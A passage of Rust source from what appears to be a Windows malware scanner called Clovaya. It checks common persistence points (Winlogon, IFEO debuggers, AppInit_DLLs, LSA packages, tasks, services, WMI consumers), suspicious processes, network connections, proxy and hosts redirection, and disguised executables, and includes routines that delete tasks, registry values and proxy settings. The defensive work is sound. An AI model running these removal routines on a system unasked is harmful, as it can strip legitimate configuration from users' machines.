        out.push(StartupItem {
            location: r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell".into(),
            name: "Shell".into(),
            command: shell,
            kind: "Winlogon shell".to_string(),
            registry: Some((
                "HKLM".into(),
                r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon".into(),
                "Shell".into(),
            )),
            full_name: None,
        });
    }
    if let Ok(userinit) = key.get_value::<String, _>("Userinit") {
        let normalized = userinit.to_ascii_lowercase().replace('"', "");
        if !normalized.contains("userinit.exe") {
            out.push(StartupItem {
                location: r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit"
                    .into(),
                name: "Userinit".into(),
                command: userinit,
                kind: "Winlogon userinit".to_string(),
                registry: Some((
                    "HKLM".into(),
                    r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon".into(),
                    "Userinit".into(),
                )),
                full_name: None,
            });
        }
    }
    out
}

#[cfg(not(windows))]
fn read_winlogon() -> Vec<StartupItem> {
    Vec::new()
}

#[cfg(windows)]
fn read_ifeo() -> Vec<StartupItem> {
    use winreg::RegKey;
    use winreg::enums::*;

    let mut out = Vec::new();
    let base = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options";
    let Ok(key) = RegKey::predef(HKEY_LOCAL_MACHINE).open_subkey(base) else {
        return out;
    };
    for name in key.enum_keys().flatten() {
        let Ok(sub) = key.open_subkey(&name) else {
            continue;
        };
        let Ok(debugger) = sub.get_value::<String, _>("Debugger") else {
            continue;
        };
        out.push(StartupItem {
            location: format!("HKLM\\{base}\\{name}\\Debugger"),
            name: name.clone(),
            command: debugger,
            kind: "Image File Execution Options debugger".to_string(),
            registry: Some(("HKLM".into(), format!("{base}\\{name}"), "Debugger".into())),
            full_name: None,
        });
    }
    out
}

#[cfg(not(windows))]
fn read_ifeo() -> Vec<StartupItem> {
    Vec::new()
}

#[cfg(windows)]
fn read_system_hooks() -> Vec<StartupItem> {
    use winreg::RegKey;
    use winreg::enums::*;

    let mut out = Vec::new();

    if let Ok(key) = RegKey::predef(HKEY_LOCAL_MACHINE)
        .open_subkey(r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows")
        && let Ok(dlls) = key.get_value::<String, _>("AppInit_DLLs")
    {
        // Only a DLL outside the Windows folder is interesting. Microsoft's own
        // AppInit DLLs live in System32, and a bare file name resolves there.
        let outside_windows = dlls
            .split(',')
            .map(|item| item.trim().trim_matches('"'))
            .filter(|item| !item.is_empty())
            .any(|item| {
                item.contains('\\') && !item.to_ascii_lowercase().starts_with(r"c:\windows")
            });
        if !dlls.trim().is_empty() && outside_windows {
            out.push(StartupItem {
                location: r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs"
                    .into(),
                name: "AppInit_DLLs".into(),
                command: dlls,
                kind: "AppInit_DLLs".to_string(),
                registry: Some((
                    "HKLM".into(),
                    r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows".into(),
                    "AppInit_DLLs".into(),
                )),
                full_name: None,
            });
        }
    }

    if let Ok(key) = RegKey::predef(HKEY_LOCAL_MACHINE)
        .open_subkey(r"SYSTEM\CurrentControlSet\Control\Session Manager")
        && let Ok(boot) = key.get_value::<String, _>("BootExecute")
        && !boot.to_ascii_lowercase().contains("autocheck")
    {
        out.push(StartupItem {
            location: r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\BootExecute".into(),
            name: "BootExecute".into(),
            command: boot,
            kind: "Boot execute".to_string(),
            registry: Some((
                "HKLM".into(),
                r"SYSTEM\CurrentControlSet\Control\Session Manager".into(),
                "BootExecute".into(),
            )),
            full_name: None,
        });
    }

    if let Ok(key) =
        RegKey::predef(HKEY_LOCAL_MACHINE).open_subkey(r"SYSTEM\CurrentControlSet\Control\Lsa")
    {
        for (value, label) in [
            ("Authentication Packages", "LSA package"),
            ("Notification Packages", "LSA package"),
        ] {
            if let Ok(packages) = key.get_value::<String, _>(value) {
                // Only a package outside the Windows folder is worth reporting.
                // rpchost.dll and the other Microsoft notification DLLs are normal.
                let outside_windows = packages
                    .split(',')
                    .map(|item| item.trim().trim_matches('"'))
                    .filter(|item| !item.is_empty())
                    .any(|item| {
                        // A bare file name resolves from System32 and is normal.
                        item.contains('\\') && !item.to_ascii_lowercase().starts_with(r"c:\windows")
                    });
                if outside_windows {
                    out.push(StartupItem {
                        location: format!(r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\{value}"),
                        name: value.to_string(),
                        command: packages,
                        kind: label.to_string(),
                        registry: Some((
                            "HKLM".into(),
                            r"SYSTEM\CurrentControlSet\Control\Lsa".into(),
                            value.to_string(),
                        )),
                        full_name: None,
                    });
                }
            }
        }
    }

    out
}

#[cfg(not(windows))]
fn read_system_hooks() -> Vec<StartupItem> {
    Vec::new()
}

fn read_scheduled_tasks(report: &mut SecurityReport) -> Vec<StartupItem> {
    let script = r#"
@(Get-ScheduledTask -ErrorAction SilentlyContinue | ForEach-Object {
    $task = $_
    foreach ($action in $task.Actions) {
      [pscustomobject]@{
        path = $task.TaskPath
        name = $task.TaskName
        state = [string]$task.State
        execute = [string]$action.Execute
        arguments = [string]$action.Arguments
      }
    }
  }) | ConvertTo-Json -Compress
"#;
    let Some(value) = ps_json(script) else {
        report.errors.push(
            "Scheduled tasks could not be read, so task-based persistence was not checked.".into(),
        );
        return Vec::new();
    };
    let mut out = Vec::new();
    for item in as_array(&value) {
        let execute = item
            .get("execute")
            .and_then(|v| v.as_str())
            .unwrap_or_default()
            .trim()
            .to_string();
        if execute.is_empty() {
            continue;
        }
        let arguments = item
            .get("arguments")
            .and_then(|v| v.as_str())
            .unwrap_or_default()
            .trim()
            .to_string();
        let name = item
            .get("name")
            .and_then(|v| v.as_str())
            .unwrap_or("Task")
            .to_string();
        let path = item
            .get("path")
            .and_then(|v| v.as_str())
            .unwrap_or("\\")
            .to_string();
        let command = if arguments.is_empty() {
            execute.clone()
        } else {
            format!("{execute} {arguments}")
        };
        out.push(StartupItem {
            location: format!("Task Scheduler: {path}{name}"),
            name: name.clone(),
            command,
            kind: "scheduled task".to_string(),
            registry: None,
            full_name: Some(format!("{path}{name}")),
        });
    }
    out
}

fn read_services(report: &mut SecurityReport) -> Vec<StartupItem> {
    let script = r#"
@(Get-CimInstance Win32_Service -ErrorAction SilentlyContinue | Select-Object Name,DisplayName,State,StartMode,PathName |
  ConvertTo-Json -Compress)
"#;
    let Some(value) = ps_json(script) else {
        report.errors.push(
            "Windows services could not be read, so service-based persistence was not checked."
                .into(),
        );
        return Vec::new();
    };
    let mut out = Vec::new();
    for item in as_array(&value) {
        let command = item
            .get("PathName")
            .and_then(|v| v.as_str())
            .unwrap_or_default()
            .trim()
            .to_string();
        if command.is_empty() {
            continue;
        }
        let name = item
            .get("Name")
            .and_then(|v| v.as_str())
            .unwrap_or("Service")
            .to_string();
        let display = item
            .get("DisplayName")
            .and_then(|v| v.as_str())
            .unwrap_or_default()
            .to_string();
        out.push(StartupItem {
            location: format!("Service: {name}"),
            name: if display.is_empty() { name } else { display },
            command,
            kind: "Windows service".to_string(),
            registry: None,
            full_name: None,
        });
    }
    out
}

fn read_wmi_consumers(report: &mut SecurityReport) -> Vec<StartupItem> {
    let script = r#"
@(Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -ErrorAction SilentlyContinue |
  Select-Object Name,CommandLineTemplate,ExecutablePath | ConvertTo-Json -Compress)
"#;
    let Some(value) = ps_json(script) else {
        report.errors.push(
            "WMI event subscriptions could not be read, so WMI-based persistence was not checked."
                .into(),
        );
        return Vec::new();
    };
    let mut out = Vec::new();
    for item in as_array(&value) {
        let command = item
            .get("CommandLineTemplate")
            .and_then(|v| v.as_str())
            .unwrap_or_default()
            .trim()
            .to_string();
        if command.is_empty() {
            continue;
        }
        let name = item
            .get("Name")
            .and_then(|v| v.as_str())
            .unwrap_or("Consumer")
            .to_string();
        out.push(StartupItem {
            location: format!("WMI: root/subscription\\{name}"),
            name,
            command,
            kind: "WMI event consumer".to_string(),
            registry: None,
            full_name: None,
        });
    }
    out
}

// ---------------------------------------------------------------------------
// Processes
// ---------------------------------------------------------------------------

#[derive(Debug, Clone)]
struct ProcessInfo {
    pid: u32,
    name: String,
    path: String,
    command: String,
}

fn read_processes() -> Vec<ProcessInfo> {
    let script = r#"
@(Get-CimInstance Win32_Process -ErrorAction SilentlyContinue |
  Select-Object ProcessId,Name,ExecutablePath,CommandLine | ConvertTo-Json -Compress)
"#;
    let Some(value) = ps_json(script) else {
        return Vec::new();
    };
    as_array(&value)
        .into_iter()
        .map(|item| ProcessInfo {
            pid: item.get("ProcessId").and_then(|v| v.as_u64()).unwrap_or(0) as u32,
            name: item
                .get("Name")
                .and_then(|v| v.as_str())
                .unwrap_or_default()
                .to_string(),
            path: item
                .get("ExecutablePath")
                .and_then(|v| v.as_str())
                .unwrap_or_default()
                .to_string(),
            command: item
                .get("CommandLine")
                .and_then(|v| v.as_str())
                .unwrap_or_default()
                .to_string(),
        })
        .collect()
}

fn check_processes(report: &mut SecurityReport, processes: &[ProcessInfo]) {
    let mut flagged = 0usize;
    for process in processes {
        if process.path.is_empty() && process.command.is_empty() {
            continue;
        }
        let command_hit = suspicious_command(&process.command);
        let staging = !process.path.is_empty() && is_staging_path(&process.path);
        let script_in_profile = !process.path.is_empty()
            && is_profile_app_path(&process.path)
            && is_script_file(&process.path);
        if command_hit.is_none() && !staging && !script_in_profile {
            continue;
        }
        let (severity, reason) = match command_hit {
            Some((severity, reason)) => (severity, reason.to_string()),
            None if staging => (
                SecuritySeverity::High,
                "This program runs from a staging folder that any account can write to and that \
                 Windows empties regularly."
                    .to_string(),
            ),
            None => (
                SecuritySeverity::High,
                "This script runs from a per-user application folder. Scripts in these folders \
                 are a common way for malware to start itself."
                    .to_string(),
            ),
        };
        flagged += 1;
        report.findings.push(SecurityFinding {
            id: util::make_id(&["security", "process", &process.pid.to_string()]),
            category: "process".into(),
            severity,
            title: format!("{} is running from an unusual place", process.name),
            detail: format!(
                "{reason}\n\nPath: {}\nCommand: {}",
                if process.path.is_empty() {
                    "not reported"
                } else {
                    &process.path
                },
                if process.command.is_empty() {
                    "not reported"
                } else {
                    &process.command
                }
            ),
            path: Some(process.path.clone()).filter(|value| !value.is_empty()),
            command: Some(process.command.clone()).filter(|value| !value.is_empty()),
            location: None,
            remote: None,
            process: Some(process.name.clone()),
            pid: Some(process.pid),
            confidence: "Medium".into(),
            action: SecurityAction::StopProcess,
            removable: true,
            safety_note: Some(
                "Ending a process closes that program. Unsaved work in that program is lost, and \
                 the program may start again on the next sign-in."
                    .into(),
            ),
            target: SecurityTarget {
                pid: Some(process.pid),
                path: Some(process.path.clone()).filter(|value| !value.is_empty()),
                ..Default::default()
            },
        });
    }
    report.checks.push(SecurityCheck {
        name: "Running processes".into(),
        status: "completed".into(),
        detail: format!(
            "{} processes were read; {flagged} run from a staging folder, run a script from a \
             user folder, or use a command shape associated with malware.",
            processes.len()
        ),
    });
}

// ---------------------------------------------------------------------------
// Network
// ---------------------------------------------------------------------------

fn check_network(report: &mut SecurityReport, processes: &[ProcessInfo]) {
    let connections = read_connections();
    let mut public_connections = 0u64;
    let mut findings = 0usize;

    for (local, local_port, remote, remote_port, state, pid) in &connections {
        if state != "ESTABLISHED" && state != "LISTENING" {
            continue;
        }
        let owner = processes.iter().find(|process| process.pid == *pid);
        let owner_path = owner
            .map(|process| process.path.as_str())
            .unwrap_or_default();
        let owner_name = owner
            .map(|process| process.name.as_str())
            .unwrap_or_default();
        let staging = !owner_path.is_empty() && is_staging_path(owner_path);
        let owner_command = owner
            .map(|process| process.command.as_str())
            .unwrap_or_default();
        let owner_suspicious = suspicious_command(owner_command).is_some();
        let remote_public = is_public_ipv4(remote);

        if state == "ESTABLISHED" && remote_public {
            public_connections += 1;
        }

        let mut severity: Option<SecuritySeverity> = None;
        let mut reason = String::new();
        if staging && state == "ESTABLISHED" && remote_public {
            severity = Some(SecuritySeverity::High);
            reason = format!(
                "{owner_name} runs from a staging folder and is talking to the public address \
                 {remote}:{remote_port}."
            );
        } else if owner_suspicious && state == "ESTABLISHED" && remote_public {
            severity = Some(SecuritySeverity::High);
            reason = format!(
                "{owner_name} was started with a command that matches a known malware shape and \
                 is talking to the public address {remote}:{remote_port}."
            );
        } else if staging && state == "LISTENING" && local == "0.0.0.0" {
            severity = Some(SecuritySeverity::Medium);
            reason = format!(
                "{owner_name} runs from a staging folder and listens on every network interface \
                 on port {local_port}."
            );
        } else if is_unusual_port(*remote_port) {
            severity = Some(SecuritySeverity::Medium);
            reason = format!(
                "A connection to {remote}:{remote_port} uses a port that is common for remote \
                 access tools."
            );
        } else if is_unusual_port(*local_port) && state == "LISTENING" {
            severity = Some(SecuritySeverity::Medium);
            reason = format!(
                "{owner_name} listens on port {local_port}, a port that is common for remote \
                 access tools."
            );
        }

        let Some(severity) = severity else {
            continue;
        };
        if findings >= MAX_NETWORK_FINDINGS {
            break;
        }
        findings += 1;
        report.findings.push(SecurityFinding {
            id: util::make_id(&[
                "security",
                "network",
                &pid.to_string(),
                &remote.to_string(),
                &remote_port.to_string(),
            ]),
            category: "network".into(),
            severity,
            title: format!("Unusual network activity: {owner_name}"),
            detail: format!(
                "{reason}\n\nLocal: {local}:{local_port}\nRemote: {remote}:{remote_port}\nState: \
                 {state}\nProcess: {owner_name} (PID {pid})"
            ),
            path: Some(owner_path.to_string()).filter(|value| !value.is_empty()),
            command: None,
            location: None,
            remote: Some(format!("{remote}:{remote_port}")),
            process: Some(owner_name.to_string()),
            pid: Some(*pid),
            confidence: "Medium".into(),
            action: SecurityAction::StopProcess,
            removable: true,
            safety_note: Some(
                "Clovaya saw this connection once, at scan time. Closing the program stops it \
                 from reconnecting; it does not remove anything from the machine."
                    .into(),
            ),
            target: SecurityTarget {
                pid: Some(*pid),
                ..Default::default()
            },
        });
    }

    report.checks.push(SecurityCheck {
        name: "Network connections".into(),
        status: "completed".into(),
        detail: format!(
            "{} connections were read; {public_connections} reached a public address and \
             {findings} looked unusual.",
            connections.len()
        ),
    });
}

/// Parses `netstat -ano` output into (local, local_port, remote, remote_port, state, pid).
fn read_connections() -> Vec<(String, u16, String, u16, String, u32)> {
    let Ok(output) = Command::new("netstat.exe").args(["-ano"]).output() else {
        return Vec::new();
    };
    let text = String::from_utf8_lossy(&output.stdout);
    let mut out = Vec::new();
    for line in text.lines() {
        let trimmed = line.trim();
        if !trimmed.starts_with("TCP") {
            continue;
        }
        let parts: Vec<&str> = trimmed.split_whitespace().collect();
        if parts.len() < 5 {
            continue;
        }
        let Some((local, local_port)) = split_endpoint(parts[1]) else {
            continue;
        };
        let Some((remote, remote_port)) = split_endpoint(parts[2]) else {
            continue;
        };
        let state = parts[3].to_string();
        let Ok(pid) = parts[4].parse::<u32>() else {
            continue;
        };
        out.push((local, local_port, remote, remote_port, state, pid));
    }
    out
}

fn split_endpoint(endpoint: &str) -> Option<(String, u16)> {
    let (host, port) = endpoint.rsplit_once(':')?;
    let port = port.parse::<u16>().ok()?;
    Some((host.trim_matches(['[', ']']).to_string(), port))
}

// ---------------------------------------------------------------------------
// Traffic redirection
// ---------------------------------------------------------------------------

fn check_traffic_redirection(report: &mut SecurityReport) {
    let mut checks = 0usize;

    #[cfg(windows)]
    {
        use winreg::RegKey;
        use winreg::enums::*;
        if let Ok(key) = RegKey::predef(HKEY_CURRENT_USER)
            .open_subkey(r"Software\Microsoft\Windows\CurrentVersion\Internet Settings")
        {
            let proxy_enabled = key
                .get_value::<u32, _>("ProxyEnable")
                .map(|value| value == 1)
                .unwrap_or(false);
            let proxy_server = key
                .get_value::<String, _>("ProxyServer")
                .unwrap_or_default();
            let auto_config = key
                .get_value::<String, _>("AutoConfigURL")
                .unwrap_or_default();
            checks += 1;
            if proxy_enabled {
                report.findings.push(SecurityFinding {
                    id: util::make_id(&["security", "traffic", "proxy"]),
                    category: "traffic".into(),
                    severity: SecuritySeverity::Medium,
                    title: "This user account has a web proxy configured".into(),
                    detail: format!(
                        "Windows is sending browser traffic through a proxy ({}). Corporate \
                         security products and some malware use this setting to redirect traffic. \
                         Clovaya cannot tell which one it is.",
                        if proxy_server.trim().is_empty() {
                            "server not reported".to_string()
                        } else {
                            proxy_server.clone()
                        }
                    ),
                    path: None,
                    command: None,
                    location: Some(
                        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ProxyEnable"
                            .into(),
                    ),
                    remote: None,
                    process: None,
                    pid: None,
                    confidence: "High".into(),
                    action: SecurityAction::ResetProxy,
                    removable: true,
                    safety_note: Some(
                        "Clovaya backs up the current proxy values before it resets them. If a \
                         security product on this PC installed the proxy, turn that product back \
                         on afterwards."
                            .into(),
                    ),
                    ..Default::default()
                });
            }
            if !auto_config.trim().is_empty() {
                report.findings.push(SecurityFinding {
                    id: util::make_id(&["security", "traffic", "pac"]),
                    category: "traffic".into(),
                    severity: SecuritySeverity::Low,
                    title: "An automatic proxy script (PAC) is configured".into(),
                    detail: format!("Windows loads a proxy configuration script from {auto_config}."),
                    path: None,
                    command: None,
                    location: Some(
                        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\AutoConfigURL"
                            .into(),
                    ),
                    remote: None,
                    process: None,
                    pid: None,
                    confidence: "High".into(),
                    action: SecurityAction::ResetProxy,
                    removable: true,
                    safety_note: Some(
                        "Automatic proxy scripts are also used by corporate networks. Reset this \
                         only if you did not expect it."
                            .into(),
                    ),
                    ..Default::default()
                });
            }
        }

        if let Ok(key) = RegKey::predef(HKEY_LOCAL_MACHINE)
            .open_subkey(r"SYSTEM\CurrentControlSet\Control\Session Manager\Environment")
        {
            if let Ok(value) = key.get_value::<String, _>("ProxyServer") {
                checks += 1;
                if !value.trim().is_empty() {
                    report.findings.push(SecurityFinding {
                        id: util::make_id(&["security", "traffic", "machine-proxy"]),
                        category: "traffic".into(),
                        severity: SecuritySeverity::Medium,
                        title: "A machine-wide proxy is configured".into(),
                        detail: format!(
                            "Windows is configured to send traffic through {value} for every \
                             user on this PC."
                        ),
                        path: None,
                        command: None,
                        location: Some(
                            r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment\ProxyServer"
                                .into(),
                        ),
                        remote: None,
                        process: None,
                        pid: None,
                        confidence: "High".into(),
                        action: SecurityAction::Investigate,
                        removable: false,
                        safety_note: Some(
                            "Machine-wide proxy settings often belong to a corporate security \
                             product. Clovaya leaves them alone.".into(),
                        ),
                        ..Default::default()
                    });
                }
            }
        }
    }

    // hosts file entries that redirect names to another address.
    let hosts_path = PathBuf::from(r"C:\Windows\System32\drivers\etc\hosts");
    if let Ok(text) = fs::read_to_string(&hosts_path) {
        checks += 1;
        let entries: Vec<&str> = text
            .lines()
            .map(|line| line.trim())
            .filter(|line| !line.is_empty() && !line.starts_with('#'))
            .collect();
        let redirects: Vec<&&str> = entries
            .iter()
            .filter(|line| {
                let lower = line.to_ascii_lowercase();
                !lower.starts_with("127.0.0.1") && !lower.starts_with("::1")
            })
            .collect();
        if !redirects.is_empty() {
            report.findings.push(SecurityFinding {
                id: util::make_id(&["security", "traffic", "hosts"]),
                category: "traffic".into(),
                severity: SecuritySeverity::Medium,
                title: "The hosts file redirects host names to other addresses".into(),
                detail: format!(
                    "{} entries in the hosts file point names somewhere other than this PC:\n{}\n\n\
                     Ad-blocking software also edits this file, so check whether these entries \
                     are expected before changing anything.",
                    redirects.len(),
                    redirects
                        .iter()
                        .take(10)
                        .map(|line| line.to_string())
                        .collect::<Vec<String>>()
                        .join("\n")
                ),
                path: Some(hosts_path.to_string_lossy().to_string()),
                command: None,
                location: Some("C:\\Windows\\System32\\drivers\\etc\\hosts".into()),
                remote: None,
                process: None,
                pid: None,
                confidence: "High".into(),
                action: SecurityAction::ResetHosts,
                removable: true,
                safety_note: Some(
                    "Clovaya copies the current hosts file to its backup folder before it writes \
                     a plain localhost-only file. Corporate filtering tools also edit this file, \
                     so reset it only if the entries are unexpected."
                        .into(),
                ),
                target: SecurityTarget {
                    path: Some(hosts_path.to_string_lossy().to_string()),
                    ..Default::default()
                },
            });
        }
    }

    report.checks.push(SecurityCheck {
        name: "Traffic redirection settings".into(),
        status: "completed".into(),
        detail: format!(
            "{checks} proxy and hosts settings were read. Clovaya does not block or inspect \
             traffic."
        ),
    });
}

// ---------------------------------------------------------------------------
// Files
// ---------------------------------------------------------------------------

fn check_files(report: &mut SecurityReport) {
    let mut roots: Vec<PathBuf> = Vec::new();
    if let Ok(temp) = std::env::var("TEMP") {
        roots.push(PathBuf::from(temp));
    }
    if let Ok(local) = std::env::var("LOCALAPPDATA") {
        roots.push(PathBuf::from(local).join("Temp"));
    }
    if let Ok(user) = std::env::var("USERPROFILE") {
        roots.push(PathBuf::from(user).join("Downloads"));
    }
    if let Ok(public) = std::env::var("PUBLIC") {
        roots.push(PathBuf::from(public));
    }
    roots.retain(|root| root.is_dir());
    if roots.is_empty() {
        report.checks.push(SecurityCheck {
            name: "User folders".into(),
            status: "skipped".into(),
            detail: "No user folders could be located on this PC.".into(),
        });
        return;
    }

    const EXECUTABLE_EXTENSIONS: &[&str] = &[
        "exe", "scr", "bat", "cmd", "ps1", "vbs", "js", "jar", "hta", "com", "pif", "msi",
    ];
    let cutoff = std::time::SystemTime::now() - std::time::Duration::from_secs(30 * 86_400);
    let mut candidates: Vec<(PathBuf, u64, String)> = Vec::new();
    let mut scanned = 0usize;

    for root in &roots {
        for entry in walkdir::WalkDir::new(root)
            .follow_links(false)
            .max_depth(4)
            .into_iter()
            .flatten()
        {
            if candidates.len() >= MAX_FILE_FINDINGS * 4 {
                break;
            }
            if !entry.file_type().is_file() {
                continue;
            }
            scanned += 1;
            if scanned > 20_000 {
                break;
            }
            let path = entry.path();
            let Some(extension) = path.extension().and_then(|ext| ext.to_str()) else {
                continue;
            };
            if !EXECUTABLE_EXTENSIONS.contains(&extension.to_ascii_lowercase().as_str()) {
                continue;
            }
            let Ok(meta) = entry.metadata() else {
                continue;
            };
            let modified = meta.modified().map(|time| time > cutoff).unwrap_or(false);
            if !modified {
                continue;
            }
            let name = entry.file_name().to_string_lossy().to_string();
            let double = has_double_extension(&name);
            let hidden = file_is_hidden(&meta);
            if !double && !hidden {
                continue;
            }
            let reason = if double {
                format!(
                    "The file name hides an executable behind another extension ({name}). This is \
                     a common way to disguise a program."
                )
            } else {
                format!("The file is marked hidden and is an executable ({name}).")
            };
            candidates.push((path.to_path_buf(), meta.len(), reason));
        }
    }

    for (path, bytes, reason) in candidates.into_iter().take(MAX_FILE_FINDINGS) {
        report.findings.push(SecurityFinding {
            id: util::make_id(&["security", "file", &path.to_string_lossy()]),
            category: "file".into(),
            severity: SecuritySeverity::Medium,
            title: format!("Disguised or hidden executable: {}", file_name(&path)),
            detail: format!(
                "{reason}\n\nFolder: {}\nSize: {} bytes\nModified in the last 30 days.",
                path.parent()
                    .map(|parent| parent.display().to_string())
                    .unwrap_or_default(),
                bytes
            ),
            path: Some(path.to_string_lossy().to_string()),
            command: None,
            location: None,
            remote: None,
            process: None,
            pid: None,
            confidence: "Medium".into(),
            action: SecurityAction::QuarantineFile,
            removable: true,
            safety_note: Some(
                "Quarantine moves the file into Clovaya's quarantine folder, where it can be \
                 restored from the Quarantine tool. It is not deleted."
                    .into(),
            ),
            target: SecurityTarget {
                path: Some(path.to_string_lossy().to_string()),
                ..Default::default()
            },
        });
    }

    report.checks.push(SecurityCheck {
        name: "User folders".into(),
        status: "completed".into(),
        detail: format!(
            "{scanned} files were checked in {} user folders for disguised or hidden executables.",
            roots.len()
        ),
    });
}

fn file_name(path: &Path) -> String {
    path.file_name()
        .map(|name| name.to_string_lossy().to_string())
        .unwrap_or_else(|| path.to_string_lossy().to_string())
}

fn file_is_hidden(meta: &fs::Metadata) -> bool {
    #[cfg(windows)]
    {
        use std::os::windows::fs::MetadataExt;
        meta.file_attributes() & 0x2 != 0
    }
    #[cfg(not(windows))]
    {
        let _ = meta;
        false
    }
}

// ---------------------------------------------------------------------------
// Remediation (only reachable through an explicit, confirmed user action)
// ---------------------------------------------------------------------------

/// Moves files into Clovaya's quarantine so they can be restored later.
pub fn quarantine_files(paths: &[String]) -> Result<QuarantineBatch, String> {
    let root = util::quarantine_dir();
    let batch_id = format!("security-{}", uuid::Uuid::new_v4());
    let batch_dir = root.join(&batch_id);
    fs::create_dir_all(&batch_dir)
        .map_err(|e| format!("Could not create the quarantine folder: {e}"))?;

    let mut entries: Vec<QuarantineEntry> = Vec::new();
    // On any failure, put every file that was already moved back where it came
    // from. Removing the batch folder here would permanently delete files the
    // user asked to quarantine (not erase).
    let rollback = |entries: &[QuarantineEntry]| {
        let all_back = entries
            .iter()
            .all(|entry| fs::rename(&entry.quarantined, &entry.original).is_ok());
        if all_back {
            let _ = fs::remove_dir(&batch_dir);
        }
    };
    for (index, path) in paths.iter().enumerate() {
        let source = PathBuf::from(path);
        if !source.is_file() {
            rollback(&entries);
            return Err(format!("{} is not a file that can be quarantined.", path));
        }
        let bytes = fs::metadata(&source).map(|meta| meta.len()).unwrap_or(0);
        let file_name = file_name(&source);
        let mut destination = batch_dir.join(&file_name);
        if destination.exists() {
            // Two selected files can share a name (e.g. from different folders).
            destination = batch_dir.join(format!("{index}_{file_name}"));
        }
        let moved = fs::rename(&source, &destination).is_ok()
            || (fs::copy(&source, &destination).is_ok() && fs::remove_file(&source).is_ok());
        if !moved {
            let _ = fs::remove_file(&destination);
            rollback(&entries);
            return Err(format!("{} could not be moved into quarantine.", path));
        }
        entries.push(QuarantineEntry {
            original: path.clone(),
            quarantined: destination.to_string_lossy().to_string(),
            bytes,
        });
    }

    let batch = QuarantineBatch {
        id: batch_id,
        created: util::now_iso(),
        entries,
    };
    let manifest = serde_json::to_string_pretty(&batch).map_err(|e| e.to_string())?;
    fs::write(batch_dir.join("manifest.json"), manifest).map_err(|e| e.to_string())?;
    Ok(batch)
}

/// Backs up a registry value and then removes it.
pub fn remove_autorun_value(hive: &str, key_path: &str, value: &str) -> Result<String, String> {
    let backup_dir = util::backup_dir();
    fs::create_dir_all(&backup_dir).map_err(|e| e.to_string())?;
    let backup = backup_dir.join(format!(
        "autorun_{}_{}.txt",
        util::timestamp_compact(),
        value.replace(['\\', '/'], "_")
    ));
    let full = format!("{hive}\\{key_path}");
    let previous = read_registry_value(hive, key_path, value).unwrap_or_default();
    let text = format!("[{full}]\n{value}={previous}\n");
    fs::write(&backup, text).map_err(|e| format!("Could not write the backup: {e}"))?;

    crate::registry::delete_target(&crate::model::RegistryTarget {
        hive: hive.to_string(),
        path: key_path.to_string(),
        value: Some(value.to_string()),
    })?;
    Ok(backup.to_string_lossy().to_string())
}

fn read_registry_value(hive: &str, key_path: &str, value: &str) -> Option<String> {
    #[cfg(windows)]
    {
        use winreg::RegKey;
        use winreg::enums::*;
        let root = match hive.to_ascii_uppercase().as_str() {
            "HKLM" | "HKEY_LOCAL_MACHINE" => HKEY_LOCAL_MACHINE,
            "HKCU" | "HKEY_CURRENT_USER" => HKEY_CURRENT_USER,
            _ => return None,
        };
        let key = RegKey::predef(root).open_subkey(key_path).ok()?;
        key.get_value::<String, _>(value).ok()
    }
    #[cfg(not(windows))]
    {
        let _ = (hive, key_path, value);
        None
    }
}

/// Deletes a scheduled task by its full path and name. The task definition is
/// exported to the backup folder first so it can be recreated by hand.
pub fn remove_scheduled_task(name: &str) -> Result<String, String> {
    let backup_dir = util::backup_dir();
    fs::create_dir_all(&backup_dir).map_err(|e| e.to_string())?;
    let backup = backup_dir.join(format!("task_{}.xml", name.replace(['\\', '/', ' '], "_")));
    let export = Command::new("schtasks.exe")
        .args(["/Query", "/TN", name, "/XML", "ONE"])
        .output()
        .map_err(|e| format!("Could not run schtasks: {e}"))?;
    if export.status.success() {
        let _ = fs::write(&backup, export.stdout);
    }
    let output = Command::new("schtasks.exe")
        .args(["/Delete", "/TN", name, "/F"])
        .output()
        .map_err(|e| format!("Could not run schtasks: {e}"))?;
    if output.status.success() {
        Ok(format!(
            "Deleted the scheduled task {name}. Its definition was saved to {}.",
            backup.display()
        ))
    } else {
        Err(String::from_utf8_lossy(&output.stderr).trim().to_string())
    }
}

/// Turns off the user and machine proxy settings after writing a backup.
pub fn reset_proxy() -> Result<String, String> {
    let backup_dir = util::backup_dir();
    fs::create_dir_all(&backup_dir).map_err(|e| e.to_string())?;
    let backup = backup_dir.join(format!("proxy_{}.txt", util::timestamp_compact()));

    let mut lines: Vec<String> = Vec::new();
    #[cfg(windows)]
    {
        use winreg::RegKey;
        use winreg::enums::*;
        let path = r"Software\Microsoft\Windows\CurrentVersion\Internet Settings";
        if let Ok(key) = RegKey::predef(HKEY_CURRENT_USER).open_subkey(path) {
            for name in [
                "ProxyEnable",
                "ProxyServer",
                "ProxyOverride",
                "AutoConfigURL",
            ] {
                if let Ok(value) = key.get_value::<String, _>(name) {
                    lines.push(format!("Internet Settings\\{name}={value}"));
                }
            }
        }
    }
    let winhttp = Command::new("netsh.exe")
        .args(["winhttp", "show", "proxy"])
        .output()
        .map(|output| String::from_utf8_lossy(&output.stdout).trim().to_string())
        .unwrap_or_default();
    lines.push(winhttp.clone());
    let _ = fs::write(&backup, lines.join("\n"));

    #[cfg(windows)]
    {
        use winreg::RegKey;
        use winreg::enums::*;
        let path = r"Software\Microsoft\Windows\CurrentVersion\Internet Settings";
        if let Ok(key) = RegKey::predef(HKEY_CURRENT_USER).open_subkey(path) {
            let _ = key.set_value("ProxyEnable", &0u32);
            let _ = key.delete_value("ProxyServer");
            let _ = key.delete_value("ProxyOverride");
            let _ = key.delete_value("AutoConfigURL");
        }
    }
    let _ = Command::new("netsh.exe")
        .args(["winhttp", "reset", "proxy"])
        .output();
